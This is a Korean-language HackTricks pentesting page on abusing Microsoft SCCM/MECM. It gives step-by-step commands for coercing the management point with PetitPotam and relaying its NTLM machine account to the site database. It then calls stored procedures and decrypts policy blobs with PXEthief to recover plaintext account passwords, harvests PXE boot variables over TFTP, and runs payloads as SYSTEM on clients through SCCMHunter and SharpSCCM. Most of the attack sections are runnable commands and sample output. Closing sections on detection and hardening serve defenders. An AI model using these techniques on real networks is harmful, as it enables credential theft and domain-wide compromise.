# <span class="translation-source-anchor" id="sccm--mecm-abuse-policy-secrets-and-client-execution"></span>SCCM / MECM 악용: 정책 비밀 정보와 클라이언트 실행

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tldr"></span>요약
**System Center Configuration Manager(SCCM) 관리 지점(MP)** 이 SMB/RPC를 통해 인증하도록 유도한 뒤 해당 NTLM 머신 계정을 **릴레이**하여 **사이트 데이터베이스(MSSQL)** 에 전달하면 `smsdbrole_MP` / `smsdbrole_MPUserSvc` 권한을 얻습니다.  이 역할을 사용하면 **운영 체제 배포(OSD)** 정책 블롭(Network Access Account 자격 증명, 작업 시퀀스 변수 등)을 노출하는 저장 프로시저를 호출할 수 있습니다.  이 블롭은 16진수로 인코딩되거나 암호화되어 있지만 **PXEthief**로 디코딩하고 복호화하면 평문 비밀 정보를 얻을 수 있습니다.<sup>[[2]](#references)</sup>

개략적인 공격 흐름:
1. MP 및 사이트 DB 검색 ↦ 인증 없이 접근할 수 있는 HTTP 엔드포인트 `/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA`.
2. 시작 `ntlmrelayx.py -t mssql://<SiteDB> -ts -socks`.
3. **PetitPotam**, PrinterBug, DFSCoerce 등을 사용해 MP가 인증하도록 유도합니다.
4. SOCKS 프록시를 통해 연결하고, 릴레이된 **<DOMAIN>\\<MP-host>$** 계정으로 `mssqlclient.py -windows-auth`를 사용합니다.
5. Execute:
   * `use CM_<SiteCode>`
   * `exec MP_GetMachinePolicyAssignments N'<UnknownComputerGUID>',N''`
   * `exec MP_GetPolicyBody N'<PolicyID>',N'<Version>'`   (또는 `MP_GetPolicyBodyAfterAuthorization`)
6. `0xFFFE` BOM을 제거하고, `xxd -r -p`로 XML로 변환합니다 → `python3 pxethief.py 7 <hex>`.

`OSDJoinAccount/OSDJoinPassword`, `NetworkAccessUsername/Password` 등의 비밀 정보를 PXE나 클라이언트에 접근하지 않고 복구할 수 있습니다.<sup>[[1]](#references)[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-enumerating-unauthenticated-mp-endpoints"></span>1. 인증 없이 접근할 수 있는 MP 엔드포인트 열거
MP ISAPI 확장 **GetAuth.dll**은 인증이 필요 없는 여러 매개변수를 노출합니다(사이트가 PKI 전용인 경우는 제외):<sup>[[1]](#references)</sup>

| 매개변수 | 용도 |
|-----------|---------|
| `MPKEYINFORMATIONMEDIA` | 사이트 서명 인증서의 공개 키와 *x86* / *x64* **알 수 없는 모든 컴퓨터** 장치의 GUID를 반환합니다. |
| `MPLIST` | 사이트에 있는 모든 관리 지점을 나열합니다. |
| `SITESIGNCERT` | 주 사이트 서명 인증서를 반환합니다(LDAP 없이 사이트 서버를 식별할 때 사용). |

이후 DB 쿼리에서 **clientID**로 사용할 GUID를 가져옵니다:
```bash
curl http://MP01.contoso.local/SMS_MP/.sms_aut?MPKEYINFORMATIONMEDIA | xmllint --format -
```

---

## <span class="translation-source-anchor" id="2-relay-the-mp-machine-account-to-mssql"></span>2. MP 머신 계정을 MSSQL로 릴레이
```bash
# 1. Start the relay listener (SMB→TDS)                              
ntlmrelayx.py -ts -t mssql://10.10.10.15 -socks -smb2support

# 2. Trigger authentication from the MP (PetitPotam example)
python3 PetitPotam.py 10.10.10.20 10.10.10.99 \
       -u alice -p P@ssw0rd! -d CONTOSO -dc-ip 10.10.10.10
```
인증 유도 공격이 실행되면 다음과 비슷한 내용이 표시됩니다:
```
[*] Authenticating against mssql://10.10.10.15 as CONTOSO/MP01$ SUCCEED
[*] SOCKS: Adding CONTOSO/MP01$@10.10.10.15(1433)
```

---

## <span class="translation-source-anchor" id="3-identify-osd-policies-via-stored-procedures"></span>3. 저장 프로시저를 통해 OSD 정책 식별
SOCKS 프록시(기본 포트 1080)를 통해 연결합니다:<sup>[[1]](#references)</sup>
```bash
proxychains mssqlclient.py CONTOSO/MP01$@10.10.10.15 -windows-auth
```
**CM_<SiteCode>** DB로 전환합니다(3자리 사이트 코드 사용, 예: `CM_001`).

### <span class="translation-source-anchor" id="31--find-unknown-computer-guids-optional"></span>3.1  알 수 없는 컴퓨터 GUID 찾기(선택 사항)
```sql
USE CM_001;
SELECT SMS_Unique_Identifier0
FROM dbo.UnknownSystem_DISC
WHERE DiscArchKey = 2; -- 2 = x64, 0 = x86
```

### <span class="translation-source-anchor" id="32--list-assigned-policies"></span>3.2  할당된 정책 목록 표시
```sql
EXEC MP_GetMachinePolicyAssignments N'e9cd8c06-cc50-4b05-a4b2-9c9b5a51bbe7', N'';
```
각 행에는 `PolicyAssignmentID`, `Body`(16진수), `PolicyID`, `PolicyVersion`이 포함됩니다.

다음 정책에 주목하세요:
* **NAAConfig** – 네트워크 액세스 계정 자격 증명
* **TS_Sequence** – 작업 순서 변수(OSDJoinAccount/Password)
* **CollectionSettings** – 실행 계정이 포함될 수 있음

### <span class="translation-source-anchor" id="33--retrieve-full-body"></span>3.3  전체 본문 가져오기
이미 `PolicyID` 및 `PolicyVersion`이 있다면 다음을 사용해 clientID 요구 사항을 건너뛸 수 있습니다:
```sql
EXEC MP_GetPolicyBody N'{083afd7a-b0be-4756-a4ce-c31825050325}', N'2.00';
```
> 중요: SSMS에서 “Maximum Characters Retrieved”을 늘리지 않으면(65535 초과) blob이 잘립니다.

---

## <span class="translation-source-anchor" id="4-decode--decrypt-the-blob"></span>4. blob 디코딩 및 복호화
```bash
# Remove the UTF-16 BOM, convert from hex → XML
echo 'fffe3c003f0078…' | xxd -r -p > policy.xml

# Decrypt with PXEthief (7 = decrypt attribute value)
python3 pxethief.py 7 $(xmlstarlet sel -t -v "//value/text()" policy.xml)
```
복구된 비밀 정보 예:
```
OSDJoinAccount : CONTOSO\\joiner
OSDJoinPassword: SuperSecret2025!
NetworkAccessUsername: CONTOSO\\SCCM_NAA
NetworkAccessPassword: P4ssw0rd123
```

---

## <span class="translation-source-anchor" id="5-relevant-sql-roles--procedures"></span>5. 관련 SQL 역할 및 프로시저
릴레이 후 로그인은 다음에 매핑됩니다:<sup>[[1]](#references)</sup>
* `smsdbrole_MP`
* `smsdbrole_MPUserSvc`

이러한 역할에는 수십 개의 EXEC 권한이 노출됩니다. 이 공격에서 사용되는 주요 권한은 다음과 같습니다:

| 저장 프로시저 | 용도 |
|------------------|---------|
| `MP_GetMachinePolicyAssignments` | `clientID`에 적용된 정책을 나열합니다. |
| `MP_GetPolicyBody` / `MP_GetPolicyBodyAfterAuthorization` | 전체 정책 본문을 반환합니다. |
| `MP_GetListOfMPsInSiteOSD` | `MPKEYINFORMATIONMEDIA` 경로에서 반환됩니다. |

다음 명령으로 전체 목록을 확인할 수 있습니다:
```sql
SELECT pr.name
FROM   sys.database_principals AS dp
JOIN   sys.database_permissions AS pe ON pe.grantee_principal_id = dp.principal_id
JOIN   sys.objects AS pr ON pr.object_id = pe.major_id
WHERE  dp.name IN ('smsdbrole_MP','smsdbrole_MPUserSvc')
  AND  pe.permission_name='EXECUTE';
```

---

## <span class="translation-source-anchor" id="6-pxe-boot-media-harvesting-sharppxe"></span>6. PXE 부팅 미디어 수집(SharpPXE)
* **UDP/4011을 통한 PXE 응답**: PXE로 구성된 배포 지점에 PXE 부팅 요청을 보냅니다. proxyDHCP 응답에는 `SMSBoot\\x64\\pxe\\variables.dat`(암호화된 구성) 및 `SMSBoot\\x64\\pxe\\boot.bcd`와 같은 부팅 경로와 선택적 암호화 키 블롭이 포함됩니다.<sup>[[4]](#references)</sup>
* **TFTP를 통해 부팅 아티팩트 가져오기**: 반환된 경로를 사용해 TFTP로 `variables.dat`를 다운로드합니다(인증 필요 없음). 파일은 작고(몇 KB) 암호화된 미디어 변수가 들어 있습니다.
* **복호화 또는 크래킹**:
  - 응답에 복호화 키가 포함되어 있다면, 키를 **SharpPXE**에 전달해 `variables.dat`를 바로 복호화합니다.
  - 키가 제공되지 않으면(PXE 미디어가 사용자 지정 암호로 보호되는 경우), SharpPXE는 오프라인 크래킹에 사용할 수 있는 **Hashcat 호환** `$sccm$aes128$...` 해시를 출력합니다. 암호를 알아낸 뒤 파일을 복호화합니다.
* **복호화된 XML 파싱**: 평문 변수에는 SCCM 배포 메타데이터(**관리 지점 URL**, **사이트 코드**, 미디어 GUID 및 기타 식별자)가 들어 있습니다. SharpPXE는 이를 파싱해 GUID/PFX/사이트 매개변수가 미리 채워진, 바로 실행 가능한 **SharpSCCM** 명령을 출력하여 후속 악용에 활용할 수 있게 합니다.
* **요구 사항**: PXE 수신기(UDP/4011) 및 TFTP에 네트워크로 연결할 수 있기만 하면 되며, 로컬 관리자 권한은 필요하지 않습니다.

---

## <span class="translation-source-anchor" id="7-sccm-client-execution-for-lateral-movement"></span>7. 측면 이동을 위한 SCCM 클라이언트 실행

이는 인증되지 않은 SCCM 취약점이 아니라 **합법적인 배포 권한의 악용**입니다. 운영자는 이미 애플리케이션을 배포하거나 클라이언트 스크립트를 만들고 승인할 수 있는 역할을 보유해야 합니다(또는 해당 권한이 있는 구성 요소나 계정을 제어해야 합니다). 결과적으로 실행은 로그인한 사용자 또는 `SYSTEM`으로 수행될 수 있으므로, 침해된 SCCM 제어 평면은 영향이 큰 측면 이동 수단이 됩니다.<sup>[[5]](#references)[[6]](#references)[[7]](#references)</sup>

### <span class="translation-source-anchor" id="client-scripts-with-sccmhunter"></span>SCCMHunter를 사용한 클라이언트 스크립트

[SCCMHunter](https://github.com/garrettfoster13/sccmhunter)로 사이트 서버에 연결한 뒤, 대상을 SCCM 리소스 ID로 확인하고 해당 컨텍스트로 전환한 다음 PowerShell 스크립트를 제출합니다. 이 도구는 임시 SCCM 스크립트를 만들고 승인 및 실행하고, 결과를 가져온 뒤 제거할 수 있습니다. 작성자가 자신의 스크립트를 승인하지 못하도록 금지한 사이트에서는 별도의 승인 자격 증명이 필요합니다.<sup>[[6]](#references)[[7]](#references)</sup>

```bash
python3 sccmhunter.py admin -u '<USER>@<DOMAIN>' -p '<PASSWORD>' -ip <SITE_SERVER>
() C:\ >> get_device <TARGET>
() (C:\) >> interact <RESOURCE_ID>
(<RESOURCE_ID>) (C:\) >> script /path/to/payload.ps1
```

일반적인 클라이언트 측 프로세스 계보는 `CcmExec.exe -> PowerShell.exe`입니다. 스크립트가 `$env:USERPROFILE`을 통해 파일을 쓰고 결과가 `C:\Windows\System32\config\systemprofile` 아래에 저장되면 선택된 실행 컨텍스트는 `SYSTEM`입니다.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="application-deployment-with-sharpsccm"></span>SharpSCCM을 사용한 애플리케이션 배포

[SharpSCCM](https://github.com/Mayyhem/SharpSCCM)은 장치에 대한 임시 애플리케이션/배포를 만들고 명령, 로컬 경로 또는 UNC 경로를 실행할 수 있습니다. `-s`는 `SYSTEM` 컨텍스트를 선택하며, 이 옵션이 없으면 `exec`는 기본적으로 로그인한 사용자로 실행됩니다. 선택한 대상/컨텍스트에서 해당 경로에 이미 접근할 수 있어야 합니다.<sup>[[5]](#references)[[7]](#references)</sup>

```powershell
SharpSCCM.exe exec -d <TARGET_DEVICE> -p C:\Temp\payload.exe -s
```

애플리케이션 실행의 프로세스 계보는 클라이언트 스크립트 기능과 다릅니다. `CcmExec.exe`가 정책을 수신하고 `CITaskMgr.dll`을 사용해 비동기 로컬 WMI 요청을 제출합니다. SCCM 공급자를 호스팅하는, 이미 실행 중인 `WmiPrvSE.exe`가 프로세스를 생성합니다. 따라서 `CcmExec.exe -> PowerShell.exe`만 감지하는 탐지기는 애플리케이션 배포를 통한 실행을 놓칩니다.<sup>[[7]](#references)[[8]](#references)</sup>

```text
CcmExec.exe
  -> CITaskMgr.dll
  -> root\CCM\CIModels:CCM_AppDeliveryType.EnforceApp
  -> IWbemServices::ExecMethodAsync

WmiPrvSE.exe
  -> AppProvider.dll -> ScriptHandler.dll -> AppExcnLib.dll
  -> ccmcore.dll!CcmCreateProcessEx / CcmCreateProcessAsUserEx
  -> CreateProcessW / CreateProcessAsUserW
  -> deployed process
```

요청에는 `AppDeliveryTypeId`, `Revision`, `ContentPath`, `ActionType`, `UserSid`, `SessionId`가 포함됩니다. `AppProvider.dll`은 해당 입력값을 읽고 배포 synclet을 확인한 뒤 `AppExcnLib.dll!CAppExecutionLibrary_RunCmdAsUser`에 도달합니다. 이후 `ccmcore.dll`의 SCCM 래퍼가 프로세스를 생성합니다. 이 때문에 페이로드의 부모 프로세스로 `CcmExec.exe`가 아니라 `WmiPrvSE.exe`가 기록됩니다.<sup>[[7]](#references)</sup>

> **리버스 엔지니어링 참고:** 64비트 COM 호출을 디컴파일했을 때 `(**(code **)(*services + 0xc8))(services, ...)`로 표시된다면, 바이트 오프셋을 포인터 크기로 나눕니다. 즉 `0xc8 / 8 = 25`입니다. `IWbemServices`의 슬롯 25를 매핑하면 `ExecMethodAsync`임을 알 수 있습니다. 이 함수는 즉시 반환하고, WMI는 요청을 공급자에게 전달합니다.<sup>[[7]](#references)[[8]](#references)</sup>

### <span class="translation-source-anchor" id="hunting-application-and-package-execution"></span>헌팅 애플리케이션 및 패키지 실행

상위 프로세스 이름에만 의존하지 말고 **모듈 로드를 프로세스 생성과 연관 지으세요**. Sysmon 이미지 로드 원격 분석을 사용하도록 설정한 상태에서 `WmiPrvSE.exe` 인스턴스 중 `C:\Windows\CCM\AppProvider.dll`을 로드하는 인스턴스를 찾은 다음, 해당 프로세스의 `ProcessGuid`를 `ParentProcessGuid`가 일치하는 후속 프로세스 생성 이벤트와 조인하세요. 엔드포인트 전반에서 자식 이미지와 명령줄을 그룹화하세요. 소수의 클라이언트에서만 관찰된 페이로드는 흔한 배포 실행기보다 우선적으로 조사할 가치가 있습니다. 희소성은 휴리스틱일 뿐 증거는 아닙니다. 정상적인 일회성 배포도 존재하며, 공격자는 광범위하게 배포할 수도 있습니다.<sup>[[7]](#references)</sup>

기준선을 설정할 때는 다음 사각지대를 고려하세요:<sup>[[7]](#references)</sup>

- x86 애플리케이션은 직접적인 애플리케이션 자식 프로세스 대신 `WmiPrvSE.exe -> C:\Windows\CCM\Ccm32BitLauncher.exe -> application`를 생성할 수 있습니다.
- **패키지** 배포는 `WmiPrvSE.exe`를 완전히 건너뛸 수 있습니다: `CcmExec.exe -> Ccm32BitLauncher.exe -> package payload`.
- 애플리케이션 배포가 의도적으로 PowerShell을 실행하여 `WmiPrvSE.exe -> PowerShell.exe`를 생성할 수 있습니다. PowerShell 스크립트 블록 로깅(이벤트 ID `4104`)은 스크립트 내용을 복구하는 데 여전히 유용합니다.

클라이언트에서 애플리케이션 설치/제거 적용 세부 정보를 수집하려면 `C:\Windows\CCM\Logs\AppEnforce.log`를 수집하세요. 반면 `execmgr.log`에는 패키지와 작업 시퀀스가 기록되므로, 애플리케이션 및 패키지 배포 경로 전반을 헌팅할 때는 두 로그를 모두 수집하세요.<sup>[[9]](#references)</sup>

---

## <span class="translation-source-anchor" id="8-detection--hardening"></span>8. 탐지 및 강화
1. **MP 로그인을 모니터링하세요** – MP 컴퓨터 계정이 해당 호스트가 아닌 IP에서 로그인하면 릴레이일 가능성이 높습니다.<sup>[[1]](#references)</sup>
2. 사이트 데이터베이스에서 **인증을 위한 확장 보호(EPA)** 를 사용하도록 설정하세요(`PREVENT-14`).
3. 사용하지 않는 NTLM을 비활성화하고, SMB 서명을 강제하며, RPC를 제한하세요(
    `PetitPotam`/`PrinterBug`에 대응할 때 사용하는 것과 동일한 완화 조치).
4. IPSec / 상호 TLS를 사용해 MP ↔ DB 통신을 강화하세요.
5. **PXE 노출을 제한하세요** – UDP/4011 및 TFTP를 신뢰할 수 있는 VLAN으로 제한하고, PXE 암호를 요구하며, `SMSBoot\\*\\pxe\\variables.dat`의 TFTP 다운로드에 경고를 설정하세요.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="see-also"></span>함께 보기
* NTLM 릴레이 기본 사항:
  
{{#ref}}
  ../ntlm/README.md
  {{#endref}}

* MSSQL 악용 및 침해 후 활동:
  
{{#ref}}
  abusing-ad-mssql.md
  {{#endref}}

## <span class="translation-source-anchor" id="references"></span>참고 자료
- [1] [관리자와 통화하고 싶습니다: 관리 지점 릴레이를 이용한 비밀 탈취](https://specterops.io/blog/2025/07/15/id-like-to-speak-to-your-manager-stealing-secrets-with-management-point-relays/)
- [2] [PXEthief](https://github.com/MWR-CyberSec/PXEThief)
- [3] [잘못된 구성 관리자 – ELEVATE-4 및 ELEVATE-5](https://github.com/subat0mik/Misconfiguration-Manager)
- [4] [SharpPXE](https://github.com/leftp/SharpPXE)
- [5] [SharpSCCM](https://github.com/Mayyhem/SharpSCCM)
- [6] [SCCMHunter](https://github.com/garrettfoster13/sccmhunter)
- [7] [SCCM 애플리케이션 실행의 실체 밝히기](https://specterops.io/blog/2026/09/10/unmasking-sccm-application-execution/)
- [8] [IWbemServices::ExecMethodAsync 메서드](https://learn.microsoft.com/en-us/windows/win32/api/wbemcli/nf-wbemcli-iwbemservices-execmethodasync)
- [9] [로그 파일 참조 - Configuration Manager](https://learn.microsoft.com/en-us/intune/configmgr/core/plan-design/hierarchy/log-files)

{{#include ../../banners/hacktricks-training.md}}
